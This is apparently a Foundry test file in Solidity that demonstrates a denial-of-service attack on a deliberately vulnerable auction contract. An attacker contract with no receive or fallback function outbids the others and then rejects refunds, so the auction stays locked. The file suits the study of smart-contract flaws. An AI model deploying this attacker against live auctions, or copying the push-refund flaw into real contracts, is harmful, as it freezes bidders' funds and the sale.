// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import {Test} from "forge-std/Test.sol";
import {DenialOfServiceAuction} from "../contracts/vulnerable/DenialOfServiceAuction.sol";

contract DoSAttacker {
    function attackBid(DenialOfServiceAuction auction) external payable {
        auction.bid{value: msg.value}();
    }
    // No receive() or fallback() -> rejects all ETH refunds
}

contract DenialOfServiceAuctionTest is Test {
    DenialOfServiceAuction internal auction;
    DoSAttacker internal attacker;

    receive() external payable {}

    function setUp() public {
        vm.deal(address(this), 10 ether);
        auction = new DenialOfServiceAuction();
        attacker = new DoSAttacker();
    }

    function testDoSLocksAuction() public {
        // 1. Legitimate bidder places first bid of 1 ETH
        auction.bid{value: 1 ether}();
        assertEq(auction.highestBidder(), address(this), "Test contract should be highest bidder");
        assertEq(auction.highestBid(), 1 ether, "Highest bid should be 1 ETH");

        // 2. Attacker outbids with 2 ETH (refunding 1 ETH to address(this) succeeds)
        attacker.attackBid{value: 2 ether}(auction);
        assertEq(auction.highestBidder(), address(attacker), "Attacker should now be highest bidder");
        assertEq(auction.highestBid(), 2 ether, "Highest bid should be 2 ETH");

        // 3. Legitimate user tries to outbid with 3 ETH -> reverts because attacker rejects ETH refund
        vm.expectRevert("Refund failed");
        auction.bid{value: 3 ether}();

        // Auction remains permanently stuck on attacker
        assertEq(auction.highestBidder(), address(attacker), "Attacker remains stuck as highest bidder");
        assertEq(auction.highestBid(), 2 ether, "Highest bid remains stuck at 2 ETH");
    }
}
